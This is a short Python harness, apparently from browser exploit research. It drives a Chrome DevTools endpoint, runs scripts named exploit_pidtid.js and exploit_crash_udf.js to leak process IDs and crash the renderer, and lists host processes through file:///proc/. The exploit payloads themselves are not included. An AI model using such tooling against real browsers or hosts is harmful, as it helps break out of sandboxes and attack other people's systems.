import subprocess, re, time, json
def run(cmd, timeout=15):
    try:
        return subprocess.run(cmd, shell=True, capture_output=True, text=True, timeout=timeout).stdout
    except subprocess.TimeoutExpired:
        return ''
def cdp_alive():
    return 'webSocketDebuggerUrl' in run("curl -s -m 2 http://192.168.9.96:9222/json")
def launch():
    run('timeout 15 python3 work/launch_peter.py >/dev/null 2>&1')
    for _ in range(5):
        time.sleep(1)
        if cdp_alive(): return
def evalpid():
    out=run('timeout 15 node work/cdp_eval.mjs "$(cat /tmp/exploit_pidtid.js)"')
    m=re.search(r'ret=(\d+)', out)
    return int(m.group(1))>>16 if m else None
def outer_pids():
    out=run("timeout 15 node /tmp/cdp_nav_html.mjs 'file:///proc/'")
    try:
        d=json.loads(out)
        return set(int(n) for n in re.findall(r'addRow\("([^"]+)"', d['html']) if n.isdigit())
    except Exception:
        return set()
def crash():
    run('timeout 15 node work/cdp_eval.mjs "$(cat /tmp/exploit_crash_udf.js)" >/dev/null 2>&1')
    time.sleep(1)
if not cdp_alive(): launch()
inner1=evalpid()
outer1=outer_pids()
print('inner1',inner1,'outer count',len(outer1),'max',max(outer1))
crash()
time.sleep(1)
if not cdp_alive(): launch()
inner2=evalpid()
outer2=outer_pids()
print('inner2',inner2,'outer count',len(outer2),'max',max(outer2))
new=sorted(outer2-outer1)
gone=sorted(outer1-outer2)
print('new outer pids',new)
print('gone outer pids',gone)
